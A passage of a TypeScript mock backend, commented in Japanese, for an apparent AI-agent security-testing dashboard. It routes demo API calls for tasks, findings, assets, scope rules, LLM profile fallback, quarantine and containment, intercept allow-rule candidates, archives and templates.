    if (node?.asset_id) ids.add(String(node.asset_id));
    for (const child of children.get(cur) ?? []) {
      if (seen.has(child.key)) continue;
      seen.add(child.key);
      queue.push(child.key);
    }
  }
  return { ids, none: false, miss: ids.size === 0 };
}

// mockApplyAssetScope は asset_scope で発見の集合を狭める。「未関連付け」は assets が空のものと、
// 削除済み資産を指す発見の両方を含める。木のそのバケットの口径と同じ。
function mockApplyAssetScope(
  list: (typeof mockFindings)[number][],
  scope: string | null,
): (typeof mockFindings)[number][] {
  if (!scope) return list;
  const { ids, none, miss } = mockAssetScopeIds(scope, list);
  if (none) {
    return list.filter((finding) => {
      const refs = finding.assets ?? [];
      return refs.length === 0 || refs.every((ref) => !mockAssets.some((a) => String(a.id) === ref.id));
    });
  }
  if (miss) return [];
  return list.filter((finding) => (finding.assets ?? []).some((ref) => ids.has(ref.id)));
}

function mockTaskCategorySnapshot(): TaskCategory[] {
  return mockTaskCategories.map((category) => ({
    ...category,
    task_count: mockTasks.filter((task) => task.category_id === category.id).length,
  }));
}

function mockScopeRows(
  companyID: number,
  input: unknown,
  existing: ScopeRow[] = [],
): { rows: ScopeRow[]; invalid: number; skipped: number } {
  if (!Array.isArray(input)) return { rows: [], invalid: 0, skipped: 0 };
  let nextID =
    mockCompanies.flatMap((company) => company.scope ?? []).reduce((max, row) => Math.max(max, row.id), 0) + 1;
  const rows: ScopeRow[] = [];
  let invalid = 0;
  let skipped = 0;
  const keys = new Set(
    existing.map((row) => `${row.kind}|${row.domain ?? row.net ?? row.value ?? row.raw.trim().toLowerCase()}`),
  );
  for (const [index, candidate] of input.entries()) {
    let rule: CompanyScopeRule | undefined;
    if (typeof candidate === "string") {
      rule = classifyCompanyScopeLine(candidate, index + 1).rule;
    } else if (candidate && typeof candidate === "object") {
      const item = candidate as { kind?: unknown; value?: unknown };
      const value = String(item.value ?? "").trim();
      if (item.kind === undefined || item.kind === "") rule = classifyCompanyScopeLine(value, index + 1).rule;
      else if (isCompanyScopeKind(item.kind)) rule = { kind: item.kind, value };
    }
    if (!rule || companyScopeRuleError(rule)) {
      invalid++;
      continue;
    }
    const normalized = normalizeCompanyScopeValue(rule);
    const row: ScopeRow = { id: nextID++, company_id: companyID, kind: rule.kind, raw: rule.value.trim() };
    if (rule.kind === "domain") row.domain = normalized;
    else if (rule.kind === "ip") row.net = `${normalized}/${normalized.includes(":") ? 128 : 32}`;
    else if (rule.kind === "cidr") row.net = normalized;
    else row.value = normalized;
    const key = `${row.kind}|${row.domain ?? row.net ?? row.value}`;
    if (keys.has(key)) {
      skipped++;
      continue;
    }
    keys.add(key);
    rows.push(row);
  }
  return { rows, invalid, skipped };
}

function mockProfileResolution(profileID: number | undefined, source: TaskLLMResolution["source"]): TaskLLMResolution {
  const profile = D.llmProfiles.find((item) => Number(item.id) === profileID);
  if (!profile) {
    return { name: "", format: "", model: "", source, available: false, reason: "LLM 設定が見つかりません" };
  }
  return {
    profile_id: Number(profile.id),
    name: profile.name,
    format: profile.format,
    model: profile.model,
    source,
    available: Boolean(profile.api_key_hint),
    reason: profile.api_key_hint ? undefined : "LLM 設定に API Key が指定されていません",
  };
}

// Mirrors the backend precedence in server/task_resolution.go:
// Agent のバインド → タスクの LLM 設定チェーン → グローバル設定 → 環境設定。
function mockRoleResolution(task: Task, agentKey: "mainagent" | "planner" | "worker"): TaskLLMResolution {
  const agent = D.agents.find((item) => item.key === agentKey);
  if (agent?.llm_profile_id) {
    const bound = mockProfileResolution(agent.llm_profile_id, "agent_binding");
    if (bound.available) return bound;
  }
  if (task.llm_profile_ids?.length) {
    if (task.active_llm_profile_id === undefined) {
      return {
        name: "",
        format: "",
        model: "",
        source: "task_chain",
        available: false,
        reason: "タスクの LLM 設定チェーンの割り当て量をすべて使い切りました",
      };
    }
    return mockProfileResolution(task.active_llm_profile_id, "task_chain");
  }
  const globalProfile = D.llmProfiles.find((item) => item.is_default);
  if (globalProfile) return mockProfileResolution(Number(globalProfile.id), "global_profile");
  return {
    name: "グローバル設定",
    format: D.llmConfig.provider,
    model: D.llmConfig.model,
    source: "environment",
    available: true,
  };
}

function bodyIDs(value: unknown): string[] {
  if (!Array.isArray(value)) return [];
  const ids = [...new Set(value.map((item) => String(item)).filter(Boolean))];
  if (ids.length > 100) throw new Error("一括操作は一度に最大100件の ID まで対応しています");
  return ids;
}

type MockIntentControlResult = { ok: boolean; state?: string; error?: string };
type MockWorkerMessage = {
  intentId: string;
  message: string;
  state: "open" | "running";
  activitySeq: number;
};

const mockWorkerMessages = new Map<string, MockWorkerMessage>();
let nextMockWorkerMessageActivitySeq = mockActivity.reduce((maximum, item) => Math.max(maximum, item.seq), 0) + 1;

function controlMockIntent(id: string, action: "pause" | "resume"): MockIntentControlResult {
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "意図が見つかりません" };
  const requiredState = action === "pause" ? "running" : "paused";
  if (intent.inherited || intent.state !== requiredState) {
    return { ok: false, state: intent.state, error: "Worker の状態が変更されました" };
  }
  intent.state = action === "pause" ? "paused" : "open";
  return { ok: true, state: intent.state };
}

function sendMockWorkerMessage(
  id: string,
  message: string,
  requestId: string,
): MockIntentControlResult & { activitySeq?: number; requestId?: string } {
  const normalizedMessage = message.trim();
  const normalizedRequestId = requestId.trim();
  if (!normalizedRequestId) return { ok: false, error: "request_id は空にできません" };
  const previous = mockWorkerMessages.get(normalizedRequestId);
  if (previous) {
    if (previous.intentId !== id || previous.message !== normalizedMessage) {
      return { ok: false, error: "request_id は別の Worker メッセージですでに使われています" };
    }
    return {
      ok: true,
      state: previous.state,
      activitySeq: previous.activitySeq,
      requestId: normalizedRequestId,
    };
  }
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "意図が見つかりません" };
  if (intent.inherited || intent.state !== "paused") {
    return {
      ok: false,
      state: intent.state,
      error: "一時停止した Worker にのみメッセージを送れます。先に一時停止してください",
    };
  }
  if (!normalizedMessage) return { ok: false, state: intent.state, error: "メッセージは空にできません" };
  if (Array.from(normalizedMessage).length > 4000) {
    return { ok: false, state: intent.state, error: "メッセージは4000文字を超えられません" };
  }

  // The real endpoint transitions the intent paused->running, records the user turn,
  // and runs it in a dedicated goroutine outside the worker pool. Keep the mock in
  // sync: flip to running immediately and emit the visible user activity.
  intent.state = "running";
  const activitySeq = nextMockWorkerMessageActivitySeq++;
  const workerMessage: MockWorkerMessage = {
    intentId: id,
    message: normalizedMessage,
    state: "running",
    activitySeq,
  };
  mockWorkerMessages.set(normalizedRequestId, workerMessage);
  mockActivity.push({
    seq: activitySeq,
    intent_id: id,
    worker: "user",
    ts: new Date().toISOString(),
    kind: "user",
    summary: normalizedMessage,
    detail: normalizedMessage,
  } satisfies Activity);
  return {
    ok: true,
    state: workerMessage.state,
    activitySeq: workerMessage.activitySeq,
    requestId: normalizedRequestId,
  };
}

function controlMockTask(id: string, action: "pause" | "resume"): BatchControlItem {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) return { id, ok: false, error: "タスクが見つかりません" };
  if (task.status === "done" || task.status === "failed" || task.status === "timeout") {
    return { id, ok: false, status: task.status, error: "終了状態のタスクは制御できません" };
  }
  if (action === "pause") {
    if (task.paused || task.status === "paused") {
      return { id, ok: false, status: task.status, error: "タスクはすでに一時停止しています" };
    }
    task.paused = true;
    task.queued = false;
    task.status = "paused";
    task.engine_mode = "paused";
  } else {
    // 隔離中のタスクは、再開では動かない。解除だけが戻す（server/goals.go:152）。
    if (task.quarantined) return { id, ok: false, status: task.status, error: mockQuarantineRefusal(task) };
    if (!task.paused && task.status !== "paused") {
      return { id, ok: false, status: task.status, error: "タスクは一時停止していません" };
    }
    task.paused = false;
    task.queued = false;
    task.status = "running";
    task.engine_mode = "exploring";
  }
  return { id, ok: true, status: task.status, queued: false };
}

const MOCK_QUARANTINE_REFUSALS: Record<string, string> = {
  forbidden_call:
    "タスクは隔離中です。Agent が禁止された操作を試みたため、止めています。理由を確かめてから、隔離を解除してください",
  repeated_denials:
    "タスクは隔離中です。拒否された操作が繰り返されたため、止めています。理由を確かめてから、隔離を解除してください",
  record_unreadable:
    "タスクは隔離中です。起動時に隔離の記録を読めなかったため、念のため止めています。記録を確かめてから、隔離を解除してください",
};

function mockQuarantineRefusal(task: { quarantine_cause?: string } | undefined): string {
  return MOCK_QUARANTINE_REFUSALS[task?.quarantine_cause ?? ""] ?? MOCK_QUARANTINE_REFUSALS.forbidden_call;
}

// GET /api/tasks/{id}/containment（server/containment.go:82）。隔離の印が冷却より先に効く。
function mockTaskContainment(id: string): { stage: string; events: D.ContainmentEvent[] } {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) throw new Error("タスクが見つかりません");
  const record = mockContainment[id];
  let stage = "normal";
  if (task.quarantined) stage = "quarantined";
  else if (record?.cooling) stage = "cooling";
  return { stage, events: structuredClone(record?.events ?? []) };
}

// POST /api/tasks/{id}/release（server/quarantine.go:72）。隔離と、数え役の冷却を外し、一時停止を解く。
// 履歴は残る。
function releaseMockTask(id: string): { id: string; ok: boolean; status: string } {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) throw new Error("タスクが見つかりません");
  if (!task.quarantined) throw new Error("タスクは隔離されていません");
  task.quarantined = false;
  delete task.quarantine_reason;
  delete task.quarantine_cause;
  delete task.quarantine_unsaved;
  const record = mockContainment[id];
  if (record) record.cooling = false;
  if (task.paused || task.status === "paused") {
    task.paused = false;
    task.queued = false;
    task.status = "running";
    task.engine_mode = "exploring";
  }
  return { id, ok: true, status: task.status };
}

// POST /api/llm/profiles/{id}/judgment（server/judgment.go:39）。モデルには問い合わせず、data の答えで採点する。
// 同じ request_id の再送には、保存した結果を返す（server/judgment.go:17）。
function runMockJudgment(profileID: string, requestID: unknown) {
  if (typeof requestID !== "string" || !/^[0-9a-f]{32}$|^[0-9a-f-]{36}$/i.test(requestID)) {
    throw new Error("invalid request id");
  }
  const key = `${profileID}:${requestID.replaceAll("-", "").toLowerCase()}`;
  const previous = mockJudgmentRequests.get(key);
  if (previous) return { run: structuredClone(previous) };
  const profile = D.llmProfiles.find((item) => item.id === profileID);
  if (!profile) throw new Error("保存済みの接続設定を確認してください");
  const result = D.judgmentResult(D.judgmentAnswers[profileID] ?? []);
  const run = { model: profile.model, status: "complete", started_at: new Date().toISOString(), result };
  mockJudgmentRequests.set(key, run);
  mockJudgmentRuns[profileID] = run;
  // 試験の直後の応答には started_at がない（server/judgment.go:119）。
  return { run: { model: run.model, status: run.status, result: structuredClone(result) } };
}

// ── RFC 0002: 拒否した接続から作る許可ルールの候補（#150）────────────────────────
// demo のタスクの許可ルールは、候補から作ったものだけを持つ。サーバーと同じく、候補は無効の許可ルールで、
// 作るだけでは何も開かない（db/task_intercept.go:129）。demo には確かめた所有がない（GET /target-ownership は空）ので、
// 公開された対象の候補は、有効にしようとしても断る（server/allow_candidate.go:52）。
const mockTaskRules: Record<string, AssetInterceptRule[]> = {};
let mockTaskRuleSeq = 0;

// POST /api/tasks/{id}/containment/{eid}/allow-candidate（server/allow_candidate.go:115）。
// 通信の拒否だけを、拒否した相手そのものの無効な許可ルールにする。同じ相手の許可ルールがあれば、それを返す。
function mockAllowCandidate(taskID: string, eventID: number) {
  if (!mockTasks.some((item) => item.id === taskID)) throw new Error("task not found");
  const event = mockContainment[taskID]?.events.find((item) => item.id === eventID);
  if (!event) throw new Error("event not found");
  const { kind, pattern } = allowCandidateRule(event);
  mockTaskRules[taskID] ??= [];
  const rules = mockTaskRules[taskID];
  const needs = { needs_ownership: hostNeedsOwnership(pattern), owned: false };
  const existing = rules.find((rule) => rule.action === "allow" && rule.kind === kind && rule.pattern === pattern);
  if (existing) return { rule: structuredClone(existing), created: false, ...needs };
  const now = new Date().toISOString();
  const rule: AssetInterceptRule = {
    id: 9000 + ++mockTaskRuleSeq,
    enabled: false,
    action: "allow",
    kind,
    pattern,
    note: `遮断の記録 #${eventID} から作った候補`,
    builtin: false,
    created_at: now,
    updated_at: now,
  };
  rules.push(rule);
  return { rule: structuredClone(rule), created: true, ...needs };
}

// server/allow_candidate.go:77 の refuseUnownedEnable。保存した無効のルールを、次の形（next）で有効にするときだけ判定する。
function refuseMockUnownedEnable(saved: AssetInterceptRule, next: Parameters<typeof allowRuleEnableRefusal>[0]) {
  if (saved.enabled || !next.enabled) return;
  const refusal = allowRuleEnableRefusal(next);
  if (refusal) throw new Error(refusal);
}

// POST /api/tasks/{id}/intercept-rules/{rid}/toggle（server/task_intercept.go:179）。候補を有効にするのは人の操作で、
// 公開された対象は所有を確かめるまで 409 で断る（server/allow_candidate.go:77）。
function toggleMockTaskRule(taskID: string, ruleID: number, enabled: boolean) {
  const rule = mockTaskRules[taskID]?.find((item) => item.id === ruleID);
  if (!rule) return undefined;
  if (enabled) refuseMockUnownedEnable(rule, { ...rule, enabled: true });
  rule.enabled = enabled;
  rule.updated_at = new Date().toISOString();
  return { ok: true, enabled };
}

// PUT /api/tasks/{id}/intercept-rules/{rid}（server/task_intercept.go:120）。入力を検査してから、toggle と同じく、
// 無効のルールを公開された対象の許可ルールとして有効にする書き換えを断る。
function updateMockTaskRule(taskID: string, ruleID: number, body: Record<string, unknown>) {
  const rule = mockTaskRules[taskID]?.find((item) => item.id === ruleID);
  if (!rule) return undefined;
  const next = {
    enabled: body.enabled === true,
    action: typeof body.action === "string" && body.action ? body.action : "block",
    kind: typeof body.kind === "string" ? body.kind : "",
    pattern: typeof body.pattern === "string" ? body.pattern.trim() : "",
    note: typeof body.note === "string" ? body.note : "",
  };
  if (next.action !== "block" && next.action !== "allow") {
    throw new Error("action は block または allow のいずれかにしてください");
  }
  if (!next.pattern) throw new Error("パターンを入力してください");
  if (!["exact_domain", "exact_url", "fuzzy_domain", "fuzzy_ip", "fuzzy_url", "exact_ip", "cidr"].includes(next.kind)) {
    throw new Error(`kind の値が正しくありません: ${next.kind}`);
  }
  if (next.kind === "exact_ip" && !isIPAddress(next.pattern)) {
    throw new Error(`exact_ip は正しい IP アドレスにしてください: ${next.pattern}`);
  }
  refuseMockUnownedEnable(rule, next);
  Object.assign(rule, next, { updated_at: new Date().toISOString() });
  return structuredClone(rule);
}

function sortMockConversations() {
  mockConversations.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    const aTime = a.pinned_at ?? a.updated_at;
    const bTime = b.pinned_at ?? b.updated_at;
    return bTime.localeCompare(aTime) || b.id - a.id;
  });
}

function sortMockTasks() {
  mockTasks.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    if (a.pinned_at !== b.pinned_at) return (b.pinned_at ?? "").localeCompare(a.pinned_at ?? "");
    return b.id.localeCompare(a.id, undefined, { numeric: true });
  });
}

function normalizedTemplateName(value: unknown): string {
  return String(value ?? "")
    .trim()
    .split(/\s+/)
    .join(" ");
}

function parseBody(body?: BodyInit | null): Record<string, unknown> {
  if (typeof body !== "string") return {};
  try {
    return JSON.parse(body) as Record<string, unknown>;
  } catch {
    return {};
  }
}

export async function mockHandle<T>(method: string, rawPath: string, body?: BodyInit | null): Promise<T> {
  advanceMockRetests();
  await delay();
  const [path, qs] = rawPath.split("?");
  const q = new URLSearchParams(qs ?? "");
  const seg = path.split("/").filter(Boolean); // ["exploration","activity"]
  const m = method.toUpperCase();
  const b = parseBody(body);
  return route(m, path, seg, q, b) as T;
}

function route(m: string, path: string, seg: string[], q: URLSearchParams, b: Record<string, unknown>): unknown {
  const task = q.get("task") ?? undefined;

  if (path === "/chat/mentions" && m === "GET") {
    const kind = q.get("kind") ?? "";
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const candidates = [
      ...D.findings.map((finding, index) => ({
        kind: "finding",
        id: index + 1,
        label: finding.name || finding.vulnclass,
        description: `${finding.severity} · ${finding.summary}`,
      })),
      ...D.companies.map((company) => ({ kind: "company", id: company.id, label: company.name, description: "企業" })),
      ...D.assets.map((asset) => ({
        kind: asset.type,
        id: asset.id,
        label:
          asset.type === "endpoint"
            ? `${asset.method || "GET"} ${asset.url}`
            : asset.app_name || asset.url || asset.domain || asset.ip || asset.bundle_id || `資産 #${asset.id}`,
        description: [asset.type, asset.page_title, asset.service_name, asset.bundle_id, asset.ip]
          .filter(Boolean)
          .join(" · "),
      })),
    ];
    const filtered = candidates
      .filter(
        (item) =>
          (!kind || kind === item.kind || (kind === "asset" && item.kind !== "finding" && item.kind !== "company")) &&
          (!query || String(item.id) === query || `${item.label} ${item.description}`.toLowerCase().includes(query)),
      )
      .sort(
        (a, b) =>
          Number(String(b.id) === query) - Number(String(a.id) === query) ||
          b.id - a.id ||
          a.kind.localeCompare(b.kind),
      );
    const offset = Math.max(0, Number(q.get("cursor")) || 0);
    return {
      items: filtered.slice(offset, offset + 20),
      next_cursor: offset + 20 < filtered.length ? String(offset + 20) : undefined,
    };
  }

  // ── auth: demo をそのままメイン画面へ入れる ──
  if (path === "/auth/status") return { initialized: true };
  if (path === "/auth/session") return { authenticated: true, user: "Liminwall" };
  if (path === "/auth/logout") return { ok: true };
  if (path === "/auth/login" || path === "/auth/init") return { token: "mock-demo" };
  if (path === "/auth/change-password") return { ok: true };

  // ── task cold archives ──
  if (path === "/task-archives" && m === "GET") {
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const state = (q.get("state") ?? "").trim();
    const filtered = mockTaskArchives.filter((archive) => {
      if (state && archive.state !== state) return false;
      if (!query) return true;
      return [archive.task_id, archive.task_name, archive.task_description].some((value) =>
        String(value ?? "")
          .toLowerCase()
          .includes(query),
      );
    });
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size).map(publicMockTaskArchive),
      total: filtered.length,
      page,
      size,
    };
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "GET") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("アーカイブが見つかりません");
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg[2] === "restore" && seg.length === 3 && m === "POST") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("アーカイブが見つかりません");
    mockRestoreArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "DELETE") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("アーカイブが見つかりません");
    mockDeleteArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (path === "/task-archives/restore/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive)
        return { id: String(id), archive_id: id, ok: false, queued: false, error: "アーカイブが見つかりません" };
      try {
        mockRestoreArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/task-archives/delete/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive)
        return { id: String(id), archive_id: id, ok: false, queued: false, error: "アーカイブが見つかりません" };
      try {
        mockDeleteArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/tasks/archive/batch" && m === "POST") {
    const requested = bodyIDs(b.task_ids);
    const selected = new Set(requested);
    const ordered: string[] = [];
    const visiting = new Set<string>();
    const visited = new Set<string>();
    const visit = (id: string) => {
      if (visited.has(id) || visiting.has(id)) return;
      visiting.add(id);
      for (const candidate of mockTasks) {
        if (!selected.has(candidate.id) || !(candidate.source_task_ids ?? []).map(String).includes(id)) continue;
        visit(candidate.id);
      }
      visiting.delete(id);
      visited.add(id);
      ordered.push(id);
    };
    for (const id of requested) visit(id);
    const byID = new Map<string, ArchiveBatchItem>();
    for (const id of ordered) {
      try {
        const archive = mockArchiveTask(id);
        byID.set(id, { id, archive_id: archive.id, ok: true, queued: true });
      } catch (error) {
        byID.set(id, { id, ok: false, queued: false, error: (error as Error).message });
      }
    }
    return {
      items: requested.map((id) => byID.get(id) ?? { id, ok: false, queued: false, error: "タスクが見つかりません" }),
    };
  }
  if (seg[0] === "tasks" && seg[2] === "archive" && seg.length === 3 && m === "POST") {
    return publicMockTaskArchive(mockArchiveTask(seg[1]));
  }

  // ── tasks ──
  if (path === "/tasks" && m === "GET") {
    sortMockTasks();
    return { tasks: mockTasks.map(publicMockTask), active: mockActiveTask };
  }
  if (path === "/tasks" && m === "POST") {
    let suffix = 1;
    while (mockTasks.some((item) => item.id === `t-new-${suffix}`)) suffix++;
    const id = `t-new-${suffix}`;
    const now = new Date();
    const profileIDs = [...((b.llm_profile_ids as number[] | undefined) ?? [])];
    const sourceTaskIDs = [...((b.source_task_ids as string[] | undefined) ?? [])];
    const companyIDs = [...new Set((b.company_ids as number[] | undefined) ?? [])];
    if (companyIDs.some((companyID) => !mockCompanies.some((company) => company.id === companyID))) {
      throw new Error("関連付けられた企業がないか、正しくありません");
    }
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("タスクの分類が見つかりません");
    const created: Task = {
      id,
      name: String(b.name ?? ""),
      category_id: category?.id,
      category_name: category?.name,
      description: String(b.description ?? "新しいタスク"),
      goal: String(b.goal ?? ""),
      status: "created",
      created_at: now.toISOString(),
      created_unix: Math.floor(now.getTime() / 1000),
      paused: false,
      active: true,
      in_flight: 0,
      findings: { critical: 0, high: 0, medium: 0, low: 0 },
      stalled: false,
      goals_total: 0,
      goals_met: 0,
      engine_mode: "idle",
      tokens: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
      llm_profile_id: profileIDs[0],
      llm_profile_ids: profileIDs,
      active_llm_profile_id: profileIDs[0],
      llm_failover_state: profileIDs.length ? "ready" : "default",
      source_task_ids: sourceTaskIDs,
      company_ids: companyIDs,
    };
    const numericTaskID = nextMockTaskAssetID++;
    mockTaskAssetIDs.set(id, numericTaskID);
    const selectedCompanies = new Set(companyIDs);
    for (const asset of mockAssets) {
      if (asset.company_id === undefined || !selectedCompanies.has(asset.company_id)) continue;
      if (!asset.task_ids.includes(numericTaskID)) asset.task_ids.push(numericTaskID);
      const company = mockCompanies.find((candidate) => candidate.id === asset.company_id);
      setMockTaskAssetSource(id, asset.id, {
        task_source: "company",
        task_source_summary: `タスク作成時に関連付けられた会社: ${company?.name ?? `#${asset.company_id}`}`,
        task_source_node_id: undefined,
      });
    }
    for (const item of mockTasks) item.active = false;
    mockTasks.unshift(created);
    mockActiveTask = id;
    return created;
  }
  if (path === "/task-categories" && m === "GET") return { categories: mockTaskCategorySnapshot() };
  if (path === "/task-categories" && m === "POST") {
    const name = normalizedTemplateName(b.name);
    if (!name) throw new Error("分類名は空にできません");
    if (mockTaskCategories.some((category) => category.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("すでに存在する分類名です");
    }
    const now = new Date().toISOString();
    const category: TaskCategory = {
      id: mockTaskCategories.reduce((maximum, item) => Math.max(maximum, item.id), 0) + 1,
      name,
      task_count: 0,
      created_at: now,
      updated_at: now,
    };
    mockTaskCategories.push(category);
    return category;
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "PATCH") {
    const category = mockTaskCategories.find((item) => item.id === Number(seg[1]));
    if (!category) throw new Error("タスクの分類が見つかりません");
    const name = normalizedTemplateName(b.name);
    if (!name) throw new Error("分類名は空にできません");
    if (mockTaskCategories.some((item) => item.id !== category.id && item.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("すでに存在する分類名です");
    }
    category.name = name;
    category.updated_at = new Date().toISOString();
    for (const task of mockTasks) {
      if (task.category_id === category.id) task.category_name = name;
    }
    return { ...category, task_count: mockTasks.filter((task) => task.category_id === category.id).length };
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "DELETE") {
    const categoryID = Number(seg[1]);
    const index = mockTaskCategories.findIndex((item) => item.id === categoryID);
    if (index < 0) throw new Error("タスクの分類が見つかりません");
    mockTaskCategories.splice(index, 1);
    for (const task of mockTasks) {
      if (task.category_id !== categoryID) continue;
      task.category_id = undefined;
      task.category_name = undefined;
    }
    return { deleted: categoryID };
  }
  if (path === "/tasks/category/batch" && m === "POST") {
    const requested = Array.isArray(b.task_ids) ? b.task_ids.map(String) : [];
    const taskIDs = [...new Set(requested)];
    if (taskIDs.length === 0 || taskIDs.length > 100) throw new Error("task_ids の件数は1〜100件にしてください");
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("タスクの分類が見つかりません");
    const items = taskIDs.map((id) => {
      const task = mockTasks.find((item) => item.id === id);
      if (!task) return { id, ok: false, error: "task not found" };
      task.category_id = category?.id;
      task.category_name = category?.name;
      return { id, ok: true };
    });
    return {
      items,
      category: category ? mockTaskCategorySnapshot().find((item) => item.id === category.id) : null,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "category" && seg.length === 3 && m === "PATCH") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("タスクが見つかりません");
    const categoryID = typeof b.category_id === "number" ? b.category_id : undefined;
    const category = categoryID === undefined ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== undefined && !category) throw new Error("タスクの分類が見つかりません");
    task.category_id = category?.id;
    task.category_name = category?.name;
    return task;
  }
  if (path === "/task-templates" && m === "GET") return { templates: mockTaskTemplates };
  if (path === "/task-templates" && m === "POST") {
    const now = new Date().toISOString();
    const name = normalizedTemplateName(b.name);
    const description = String(b.description ?? "").trim();
    const goal = String(b.goal ?? "").trim();
    if (!name || !description || !goal) throw new Error("テンプレート名・説明・目標を入力してください");
    if (
      mockTaskTemplates.some((template) => normalizedTemplateName(template.name).toLowerCase() === name.toLowerCase())
    ) {
      throw new Error("すでに存在するテンプレート名です");
    }
    const nextID = mockTaskTemplates.reduce((max, template) => Math.max(max, template.id), 0) + 1;
    const created: TaskTemplate = {
      id: nextID,
      name,
      description,
      goal,
      created_at: now,
      updated_at: now,
    };
    mockTaskTemplates.unshift(created);
    return created;
  }
  if (seg[0] === "task-templates" && seg.length === 2 && m === "PATCH") {
    const template = mockTaskTemplates.find((item) => item.id === Number(seg[1]));
    if (!template) return {};
    const name = typeof b.name === "string" ? normalizedTemplateName(b.name) : template.name;
    const description = typeof b.description === "string" ? b.description.trim() : template.description;
    const goal = typeof b.goal === "string" ? b.goal.trim() : template.goal;
    if (!name || !description || !goal) throw new Error("テンプレート名・説明・目標を入力してください");
    if (
      mockTaskTemplates.some(
        (item) => item.id !== template.id && normalizedTemplateName(item.name).toLowerCase() === name.toLowerCase(),
      )
    ) {
      throw new Error("すでに存在するテンプレート名です");
    }
    template.name = name;
    template.description = description;
    template.goal = goal;
    template.updated_at = new Date().toISOString();
    mockTaskTemplates.sort((a, b) => b.updated_at.localeCompare(a.updated_at) || b.id - a.id);
    return template;
  }
  if (seg[0] === "task-templates" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    const index = mockTaskTemplates.findIndex((item) => item.id === id);
    if (index >= 0) mockTaskTemplates.splice(index, 1);
    return { deleted: id };
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "GET") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("タスクが見つかりません");
    return publicMockTask(task);
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "PATCH") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("タスクが見つかりません");
    if (typeof b.name === "string") task.name = b.name.trim();
    if (typeof b.pinned === "boolean") {
      task.pinned = b.pinned;
      task.pinned_at = b.pinned ? (task.pinned_at ?? new Date().toISOString()) : null;
    }
    sortMockTasks();
    return structuredClone(task);
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "DELETE") {
    const id = seg[1];
    const numericTaskID = mockTaskAssetID(id);
    const index = mockTasks.findIndex((item) => item.id === id);
    if (index >= 0) mockTasks.splice(index, 1);
    mockTaskAssetIDs.delete(id);
    deleteMockTaskAssetSources(id);
    if (numericTaskID !== undefined) {
      for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((taskID) => taskID !== numericTaskID);
    }

    let findingsDeleted = 0;
    if (b.delete_findings) {
      for (let i = mockFindings.length - 1; i >= 0; i--) {
        if (mockFindings[i].task_id !== id) continue;
        mockFindings.splice(i, 1);
        findingsDeleted++;
      }
    } else {
      // PostgreSQL uses ON DELETE SET NULL for retained findings. Keep the mock
      // grouped view consistent by moving them into the unassigned/deleted bucket.
      for (const finding of mockFindings) {
        if (finding.task_id !== id) continue;
        finding.task_id = undefined;
        finding.task_description = "";
      }
    }

    let llmRecordsDeleted = 0;
    if (b.delete_llm_records) {
      for (let i = mockLLMRecords.length - 1; i >= 0; i--) {
        if (mockLLMRecords[i].task_id !== id) continue;
        mockLLMRecords.splice(i, 1);
        llmRecordsDeleted++;
      }
    }

    if (mockActiveTask === id) {
      const nextActive = mockTasks[0]?.id ?? "";
      mockActiveTask = nextActive;
